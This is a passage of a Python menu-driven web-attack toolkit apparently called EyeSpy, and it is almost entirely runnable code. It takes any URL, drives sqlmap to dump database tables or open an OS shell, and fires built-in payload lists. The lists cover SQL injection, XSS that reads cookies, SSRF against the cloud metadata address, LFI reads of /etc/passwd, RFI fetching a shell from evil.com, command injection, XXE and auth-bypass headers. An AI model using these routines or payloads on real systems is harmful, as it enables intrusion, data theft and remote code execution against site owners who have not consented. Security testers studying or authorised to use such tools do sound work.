                version_match = re.search(r'Magento[/\\s]*([0-9.]+)', r.text)
                if version_match:
                    print(f"{Colors.GREEN}Version: {version_match.group(1)}{Colors.END}")
            except:
                pass
                
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def web_testing(self):
        """Web application testing menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│           WEB APPLICATION TESTING           │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 25                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} SQL Injection (sqlmap)    {Colors.GREEN}[14]{Colors.END} XSS Scanner
{Colors.GREEN}[02]{Colors.END} SQLMap Advanced          {Colors.GREEN}[15]{Colors.END} CSRF Checker
{Colors.GREEN}[03]{Colors.END} Manual SQLi Testing      {Colors.GREEN}[16]{Colors.END} SSRF Checker
{Colors.GREEN}[04]{Colors.END} Blind SQLi Testing       {Colors.GREEN}[17]{Colors.END} Open Redirect Check
{Colors.GREEN}[05]{Colors.END} Time-based SQLi          {Colors.GREEN}[18]{Colors.END} File Upload Check
{Colors.GREEN}[06]{Colors.END} XSS Scanner              {Colors.GREEN}[19]{Colors.END} LFI/RFI Scanner
{Colors.GREEN}[07]{Colors.END} Directory Brute Force    {Colors.GREEN}[20]{Colors.END} Command Injection
{Colors.GREEN}[08]{Colors.END} WordPress Scanner        {Colors.GREEN}[21]{Colors.END} XXE Scanner
{Colors.GREEN}[09]{Colors.END} Joomla Scanner           {Colors.GREEN}[22]{Colors.END} SSTI Scanner
{Colors.GREEN}[10]{Colors.END} Drupal Scanner           {Colors.GREEN}[23]{Colors.END} GraphQL Scanner
{Colors.GREEN}[11]{Colors.END} Magento Scanner          {Colors.GREEN}[24]{Colors.END} API Security Check
{Colors.GREEN}[12]{Colors.END} Parameter Discovery      {Colors.GREEN}[25]{Colors.END} Back to Main Menu
{Colors.GREEN}[13]{Colors.END} Form Fuzzer

{Colors.YELLOW}EyeSpy@web:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.sql_injection()
            elif choice == '2' or choice == '02':
                self.sqlmap_advanced()
            elif choice == '3' or choice == '03':
                self.manual_sqli()
            elif choice == '4' or choice == '04':
                self.blind_sqli()
            elif choice == '5' or choice == '05':
                self.time_based_sqli()
            elif choice == '6' or choice == '06':
                self.xss_scanner()
            elif choice == '7' or choice == '07':
                self.dir_bruteforce()
            elif choice == '8' or choice == '08':
                self.wp_scan()
            elif choice == '9' or choice == '09':
                self.joomla_scan()
            elif choice == '10':
                self.drupal_scan()
            elif choice == '11':
                self.magento_scan()
            elif choice == '12':
                self.param_discovery()
            elif choice == '13':
                self.form_fuzzer()
            elif choice == '14':
                self.xss_scanner_advanced()
            elif choice == '15':
                self.csrf_checker()
            elif choice == '16':
                self.ssrf_checker()
            elif choice == '17':
                self.open_redirect()
            elif choice == '18':
                self.file_upload_check()
            elif choice == '19':
                self.lfi_rfi_scanner()
            elif choice == '20':
                self.command_injection()
            elif choice == '21':
                self.xxe_scanner()
            elif choice == '22':
                self.ssti_scanner()
            elif choice == '23':
                self.graphql_scanner()
            elif choice == '24':
                self.api_security()
            elif choice == '25':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def sql_injection(self):
        """SQL injection using sqlmap"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SQL Injection                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("sqlmap"):
            print(f"{Colors.RED}[!] sqlmap not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install sqlmap{Colors.END}")
            self.pause()
            return
        
        url = input(f"{Colors.YELLOW}[?] Enter URL with parameter (e.g., http://example.com/page.php?id=1): {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}SQLMap Options:{Colors.END}")
        print("  1. Basic scan")
        print("  2. Get databases")
        print("  3. Get tables")
        print("  4. Dump data")
        print("  5. OS shell")
        print("  6. Custom options")
        
        option = input(f"\n{Colors.YELLOW}[?] Choose option (1-6): {Colors.END}").strip()
        
        cmd = ["sqlmap", "-u", url, "--batch", "--random-agent"]
        
        if option == '2':
            cmd.extend(["--dbs"])
        elif option == '3':
            db = input(f"{Colors.YELLOW}[?] Database name: {Colors.END}").strip()
            cmd.extend(["-D", db, "--tables"])
        elif option == '4':
            db = input(f"{Colors.YELLOW}[?] Database name: {Colors.END}").strip()
            table = input(f"{Colors.YELLOW}[?] Table name: {Colors.END}").strip()
            cmd.extend(["-D", db, "-T", table, "--dump"])
        elif option == '5':
            cmd.extend(["--os-shell"])
        elif option == '6':
            custom = input(f"{Colors.YELLOW}[?] Enter custom sqlmap options: {Colors.END}").strip()
            cmd = ["sqlmap", "-u", url] + custom.split()
        
        print(f"\n{Colors.BLUE}[*] Running: {' '.join(cmd)}{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def sqlmap_advanced(self):
        """Advanced sqlmap options"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SQLMap Advanced                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("sqlmap"):
            print(f"{Colors.RED}[!] sqlmap not installed{Colors.END}")
            self.pause()
            return
        
        url = input(f"{Colors.YELLOW}[?] Enter URL: {Colors.END}").strip()
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Advanced Techniques:{Colors.END}")
        print("  --technique=BEUSTQ     - Blind/Error/Union/Stack/Time/Inline")
        print("  --level=1-5            - Level of tests (1-5)")
        print("  --risk=1-3             - Risk of tests (1-3)")
        print("  --threads=10           - Number of threads")
        print("  --dbms=mysql           - Force DBMS type")
        print("  --os=linux              - Force OS type")
        print("  --tamper=space2comment - Use tamper script")
        
        custom = input(f"\n{Colors.YELLOW}[?] Enter custom sqlmap options: {Colors.END}").strip()
        
        cmd = ["sqlmap", "-u", url, "--batch"] + custom.split()
        
        print(f"\n{Colors.BLUE}[*] Running: {' '.join(cmd)}{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def manual_sqli(self):
        """Manual SQL injection testing"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Manual SQLi Testing               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL to test: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        payloads = [
            "'",
            "''",
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' OR 1=1--",
            "' OR '1'='1'/*",
            "admin'--",
            "admin' #",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "') UNION SELECT NULL--",
            "')) UNION SELECT NULL--",
            "' AND 1=1--",
            "' AND 1=2--",
            "' AND '1'='1",
            "' AND '1'='2",
            "' AND SLEEP(5)--",
            "' AND SLEEP(5) AND '1'='1",
            "' AND BENCHMARK(5000000,MD5('test'))--"
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing {len(payloads)} payloads...{Colors.END}\n")
        
        try:
            import requests
            for payload in payloads:
                test_url = url.replace("FUZZ", payload) if "FUZZ" in url else url + payload
                try:
                    start = time.time()
                    response = requests.get(test_url, timeout=10)
                    elapsed = time.time() - start
                    
                    if elapsed > 5:
                        print(f"{Colors.YELLOW}[!] Time-based anomaly: {payload}{Colors.END}")
                    elif "error" in response.text.lower() or "mysql" in response.text.lower() or "sql" in response.text.lower():
                        print(f"{Colors.GREEN}[+] Possible SQL error: {payload}{Colors.END}")
                    elif response.status_code == 200:
                        pass
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def blind_sqli(self):
        """Blind SQL injection testing"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Blind SQLi Testing                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL to test: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing for blind SQL injection...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This checks for boolean-based blind SQLi{Colors.END}\n")
        
        payloads = [
            ("' AND '1'='1", "' AND '1'='2"),
            ("' AND 1=1--", "' AND 1=2--"),
            ("' AND 1=1#", "' AND 1=2#"),
            ("' AND 1=1/*", "' AND 1=2/*"),
            ("') AND '1'='1", "') AND '1'='2"),
            ("')) AND '1'='1", "')) AND '1'='2"),
        ]
        
        try:
            import requests
            for true_payload, false_payload in payloads:
                true_url = url.replace("FUZZ", true_payload) if "FUZZ" in url else url + true_payload
                false_url = url.replace("FUZZ", false_payload) if "FUZZ" in url else url + false_payload
                
                try:
                    true_response = requests.get(true_url, timeout=5)
                    false_response = requests.get(false_url, timeout=5)
                    
                    if len(true_response.text) != len(false_response.text):
                        print(f"{Colors.GREEN}[+] Possible blind SQLi: {true_payload}{Colors.END}")
                        break
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def time_based_sqli(self):
        """Time-based SQL injection testing"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│          Time-based SQLi Testing             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL to test: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        payloads = [
            "' AND SLEEP(5)--",
            "' AND BENCHMARK(5000000,MD5('test'))--",
            "'; WAITFOR DELAY '00:00:05'--",
            "' OR SLEEP(5)--",
            "' OR BENCHMARK(5000000,MD5('test'))--",
            "1' AND SLEEP(5)--",
            "1' AND BENCHMARK(5000000,MD5('test'))--",
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing for time-based SQL injection...{Colors.END}")
        
        try:
            import requests
            baseline = time.time()
            requests.get(url, timeout=10)
            baseline_time = time.time() - baseline
            
            print(f"{Colors.GREEN}Baseline response time: {baseline_time:.2f}s{Colors.END}\n")
            
            for payload in payloads:
                test_url = url.replace("FUZZ", payload) if "FUZZ" in url else url + payload
                try:
                    start = time.time()
                    requests.get(test_url, timeout=10)
                    elapsed = time.time() - start
                    
                    if elapsed > baseline_time + 4:
                        print(f"{Colors.GREEN}[+] Time-based anomaly: {payload} ({elapsed:.2f}s){Colors.END}")
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def xss_scanner_advanced(self):
        """Advanced XSS scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Advanced XSS Scanner              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL to test: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<details open ontoggle=alert('XSS')>",
            "<select autofocus onfocus=alert('XSS')>",
            "<textarea autofocus onfocus=alert('XSS')>",
            "<keygen autofocus onfocus=alert('XSS')>",
            "<video><source onerror=alert('XSS')>",
            "<audio><source onerror=alert('XSS')>",
            "<iframe srcdoc='<script>alert(\"XSS\")</script>'></iframe>",
            "javascript:alert('XSS')",
            "\"><script>alert('XSS')</script>",
            "'><script>alert('XSS')</script>",
            "</script><script>alert('XSS')</script>",
            "<img src=\"x\" onerror=\"alert('XSS')\">",
            "<img src=x onerror=alert(String.fromCharCode(88,83,83))>",
            "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))>",
            "<svg/onload=alert(1)//",
            "<img src=1 onerror=alert(1)>",
            "<img src=1 onerror=confirm(1)>",
            "<img src=1 onerror=prompt(1)>",
            "<script>alert(document.cookie)</script>",
            "<script>alert(document.domain)</script>"
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing {len(payloads)} XSS payloads...{Colors.END}\n")
        
        try:
            import requests
            for payload in payloads:
                test_url = url.replace("FUZZ", payload) if "FUZZ" in url else url + urllib.parse.quote(payload)
                try:
                    response = requests.get(test_url, timeout=5)
                    if payload in response.text:
                        print(f"{Colors.GREEN}[+] Possible XSS: {payload[:50]}...{Colors.END}")
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def param_discovery(self):
        """Parameter discovery"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           Parameter Discovery                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter base URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        common_params = [
            'id', 'page', 'cat', 'dir', 'search', 'q', 's', 'query', 'keyword',
            'name', 'user', 'username', 'email', 'pass', 'password', 'pwd',
            'file', 'path', 'folder', 'root', 'dir', 'document', 'doc',
            'action', 'mode', 'mod', 'op', 'func', 'command', 'cmd', 'exec',
            'url', 'uri', 'link', 'redirect', 'return', 'ret', 'rurl',
            'data', 'json', 'xml', 'format', 'callback', 'cb', 'jsonp',
            'token', 'auth', 'key', 'api', 'apikey', 'secret', 'hash',
            'debug', 'test', 'admin', 'root', 'user_id', 'post_id', 'article_id'
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing {len(common_params)} common parameters...{Colors.END}\n")
        
        try:
            import requests
            found = []
            for param in common_params:
                test_url = f"{url}?{param}=test"
                try:
                    response = requests.get(test_url, timeout=2)
                    if response.status_code != 404:
                        print(f"{Colors.GREEN}[+] Parameter may exist: {param}{Colors.END}")
                        found.append(param)
                except:
                    pass
            
            print(f"\n{Colors.GREEN}Found {len(found)} potential parameters{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Discovery failed: {e}{Colors.END}")
        
        self.pause()
    
    def form_fuzzer(self):
        """Form fuzzer"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Form Fuzzer                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter form URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] This feature is under construction{Colors.END}")
        print(f"{Colors.YELLOW}[!] For advanced form fuzzing, use: ffuf, wfuzz, or Burp Suite{Colors.END}")
        
        self.pause()
    
    def csrf_checker(self):
        """CSRF vulnerability checker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               CSRF Checker                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter form URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Checking for CSRF tokens...{Colors.END}")
        
        try:
            import requests
            response = requests.get(url, timeout=5)
            
            # Look for common CSRF token names
            csrf_patterns = [
                'csrf', 'token', '_token', 'csrf_token', 'csrfmiddlewaretoken',
                'authenticity_token', 'xsrf', '_xsrf', 'csrf-token'
            ]
            
            found = False
            for pattern in csrf_patterns:
                if pattern in response.text.lower():
                    print(f"{Colors.GREEN}[+] Found potential CSRF token: {pattern}{Colors.END}")
                    found = True
            
            if not found:
                print(f"{Colors.YELLOW}[!] No CSRF tokens found - may be vulnerable{Colors.END}")
            
            # Check if form uses GET
            if 'method="get"' in response.text.lower():
                print(f"{Colors.YELLOW}[!] Form uses GET method - may be vulnerable{Colors.END}")
                
        except Exception as e:
            print(f"{Colors.RED}[!] Check failed: {e}{Colors.END}")
        
        self.pause()
    
    def ssrf_checker(self):
        """SSRF vulnerability checker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SSRF Checker                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL with parameter: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing for SSRF...{Colors.END}")
        
        # Test with internal IPs
        test_urls = [
            'http://127.0.0.1:80',
            'http://127.0.0.1:443',
            'http://127.0.0.1:22',
            'http://localhost:80',
            'http://169.254.169.254/latest/meta-data/',
            'http://169.254.169.254/latest/user-data/',
            'file:///etc/passwd',
            'gopher://localhost:8080',
            'dict://localhost:11211',
            'ftp://localhost:21'
        ]
        
        try:
            import requests
            for test_url in test_urls:
                test_full = url.replace("FUZZ", test_url) if "FUZZ" in url else url + urllib.parse.quote(test_url)
                try:
                    response = requests.get(test_full, timeout=3)
                    if response.status_code == 200:
                        print(f"{Colors.GREEN}[+] Possible SSRF: {test_url}{Colors.END}")
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def open_redirect(self):
        """Open redirect checker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Open Redirect Checker             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL with redirect parameter: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        test_urls = [
            'http://evil.com',
            'https://evil.com',
            '//evil.com',
            '/\\evil.com',
            'https://evil.com@google.com',
            'https://google.com@evil.com',
            'https://evil.com#google.com',
            'https://evil.com?google.com',
            '../',
            '..\\',
            '///',
            '//',
            '%2F%2Fevil.com',
            '%2F%5Cevil.com',
            'http://127.0.0.1',
            'javascript:alert(1)',
            'data:text/html,<script>alert(1)</script>'
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing for open redirects...{Colors.END}")
        
        try:
            import requests
            for test_url in test_urls:
                test_full = url.replace("FUZZ", test_url) if "FUZZ" in url else url + urllib.parse.quote(test_url)
                try:
                    response = requests.get(test_full, timeout=3, allow_redirects=False)
                    if response.status_code in [301, 302, 303, 307, 308]:
                        location = response.headers.get('Location', '')
                        if any(evil in location for evil in ['evil.com', '127.0.0.1', 'javascript:']):
                            print(f"{Colors.GREEN}[+] Open redirect: {test_url} -> {location}{Colors.END}")
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def file_upload_check(self):
        """File upload vulnerability check"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           File Upload Checker                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter upload form URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Checking for file upload vulnerabilities...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Manual testing required with tools like Burp Suite{Colors.END}")
        
        print(f"\n{Colors.CYAN}Things to test:{Colors.END}")
        print("  - Extension bypass (.php, .php5, .phtml)")
        print("  - Content-Type manipulation")
        print("  - Double extensions (file.jpg.php)")
        print("  - Null byte injection (file.php%00.jpg)")
        print("  - MIME type bypass")
        print("  - Size limits")
        print("  - Client-side validation bypass")
        print("  - Race conditions")
        
        self.pause()
    
    def lfi_rfi_scanner(self):
        """LFI/RFI scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               LFI/RFI Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL with file parameter: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        lfi_payloads = [
            '../../../etc/passwd',
            '....//....//....//etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
            '..%252f..%252f..%252fetc%252fpasswd',
            '/etc/passwd',
            'C:\\windows\\win.ini',
            'php://filter/convert.base64-encode/resource=index.php',
            'expect://ls',
            'file:///etc/passwd'
        ]
        
        rfi_payloads = [
            'http://evil.com/shell.txt',
            'https://evil.com/shell.txt',
            'ftp://evil.com/shell.txt',
            'data:text/plain,<?php phpinfo(); ?>',
            'expect://ls'
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing LFI payloads...{Colors.END}")
        
        try:
            import requests
            for payload in lfi_payloads:
                test_url = url.replace("FUZZ", payload) if "FUZZ" in url else url + payload
                try:
                    response = requests.get(test_url, timeout=5)
                    if 'root:' in response.text or '[extensions]' in response.text:
                        print(f"{Colors.GREEN}[+] LFI found: {payload}{Colors.END}")
                        break
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def command_injection(self):
        """Command injection checker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           Command Injection Checker         │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL with parameter: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        payloads = [
            '; ls',
            '| ls',
            '|| ls',
            '& ls',
            '&& ls',
            '`ls`',
            '$(ls)',
            '; whoami',
            '| whoami',
            '; id',
            '| id',
            '; ping -c 1 127.0.0.1',
            '| ping -c 1 127.0.0.1',
            '; echo vulnerable',
            '| echo vulnerable'
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing command injection...{Colors.END}")
        
        try:
            import requests
            for payload in payloads:
                test_url = url.replace("FUZZ", payload) if "FUZZ" in url else url + urllib.parse.quote(payload)
                try:
                    response = requests.get(test_url, timeout=5)
                    if 'uid=' in response.text or 'root' in response.text or 'vulnerable' in response.text:
                        print(f"{Colors.GREEN}[+] Command injection possible: {payload}{Colors.END}")
                        break
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def xxe_scanner(self):
        """XXE scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               XXE Scanner                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL that accepts XML: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing XXE...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Manual testing with Burp Suite recommended{Colors.END}")
        
        print(f"\n{Colors.CYAN}XXE Test Payload:{Colors.END}")
        print("""<?xml version="1.0"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>""")
        
        self.pause()
    
    def ssti_scanner(self):
        """SSTI scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SSTI Scanner                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL with parameter: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        payloads = [
            '{{7*7}}',
            '${7*7}',
            '{{7*\'7\'}}',
            '<%= 7*7 %>',
            '{{config}}',
            '{{self.__class__.__mro__}}',
            '{{7*7}}',
            '{{7*7|safe}}',
            '{{7*7}}',
            '${{7*7}}',
            '@@7*7@@',
            '#{7*7}'
        ]
        
        print(f"\n{Colors.BLUE}[*] Testing SSTI...{Colors.END}")
        
        try:
            import requests
            for payload in payloads:
                test_url = url.replace("FUZZ", payload) if "FUZZ" in url else url + urllib.parse.quote(payload)
                try:
                    response = requests.get(test_url, timeout=5)
                    if '49' in response.text:
                        print(f"{Colors.GREEN}[+] SSTI possible: {payload}{Colors.END}")
                        break
                except:
                    pass
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def graphql_scanner(self):
        """GraphQL scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               GraphQL Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter GraphQL endpoint URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing GraphQL endpoint...{Colors.END}")
        
        introspection_query = """
{
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          kind
        }
      }
    }
  }
}
"""
        
        try:
            import requests
            response = requests.post(url, json={'query': introspection_query}, timeout=5)
            if response.status_code == 200:
                print(f"{Colors.GREEN}[+] Introspection query successful{Colors.END}")
                data = response.json()
                if 'data' in data and '__schema' in data['data']:
                    print(f"{Colors.GREEN}[✓] Schema information retrieved{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[-] Introspection failed (status {response.status_code}){Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def api_security(self):
        """API security checker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               API Security Checker           │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter API endpoint: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing API security...{Colors.END}")
        
        try:
            import requests
            
            # Test different HTTP methods
            methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'HEAD']
            for method in methods:
                try:
                    response = requests.request(method, url, timeout=3)
                    print(f"{Colors.GREEN}{method}: {response.status_code}{Colors.END}")
                except:
                    print(f"{Colors.YELLOW}{method}: Failed{Colors.END}")
            
            # Test authentication bypass
            print(f"\n{Colors.CYAN}Testing auth bypass...{Colors.END}")
            headers = {
                'X-Forwarded-For': '127.0.0.1',
                'X-Forwarded-Host': 'localhost',
                'X-Original-URL': '/admin',
                'X-Rewrite-URL': '/admin',
                'X-Custom-IP-Authorization': '127.0.0.1'
            }
            
            for header, value in headers.items():
                try:
                    response = requests.get(url, headers={header: value}, timeout=3)
                    if response.status_code == 200:
                        print(f"{Colors.GREEN}[+] {header} bypass possible{Colors.END}")
                except:
                    pass
                    
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def db_assessment(self):
        """Database assessment menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
